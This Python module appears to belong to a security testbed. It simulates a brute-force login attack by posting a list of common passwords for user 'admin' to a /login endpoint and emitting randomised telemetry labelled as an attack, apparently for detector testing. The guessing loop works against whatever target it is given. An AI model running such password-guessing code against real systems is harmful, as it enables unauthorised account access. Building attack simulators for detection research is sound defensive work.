"""Brute force simulation: tries a wordlist against /login (localhost only)."""
import random
import time
import requests as req
from attacks.attack_base import BaseAttack

_USERNAME = "admin"
_WORDLIST = [
    "password", "123456", "admin", "letmein", "qwerty",
    "abc123", "monkey", "dragon", "master", "12345678",
    "pass", "root", "toor", "test", "password123",
]


class BruteForceAttack(BaseAttack):
    """Simulates a brute force attack by trying a wordlist against /login."""

    def run(self) -> None:
        """Iterate the wordlist against /login and emit telemetry."""
        url = f"http://{self.target}:{self.port}/login"
        print(f"[BruteForce] Targeting {url} as user '{_USERNAME}'")
        deadline = time.time() + self.duration
        attempt = 0

        while time.time() < deadline:
            for pwd in _WORDLIST:
                if time.time() >= deadline:
                    break
                attempt += 1
                try:
                    r = req.post(url, json={"username": _USERNAME, "password": pwd}, timeout=3)
                    self.send_telemetry(
                        dst_port=22,
                        src_ip="127.0.0.1",
                        src_port=random.randint(40000, 65000),
                        fwd_pkts=random.randint(15, 50),
                        bwd_pkts=random.randint(5, 15),
                        syn=1,
                        ack=1,
                        pkt_len=120,
                        duration_us=random.uniform(3000, 10000),
                        attack_type="BruteForce",
                    )
                    status = "[OK] SUCCESS" if r.status_code == 200 else f"[FAIL] {r.status_code}"
                    print(f"  [{attempt:3d}] password='{pwd}' -> {status}")
                    if r.status_code == 200:
                        return
                except Exception as exc:
                    print(f"  [{attempt:3d}] ERROR: {exc}")
                time.sleep(0.1)

        print(f"\n[BruteForce] Attack finished after {self.duration}s. {attempt} attempts.")
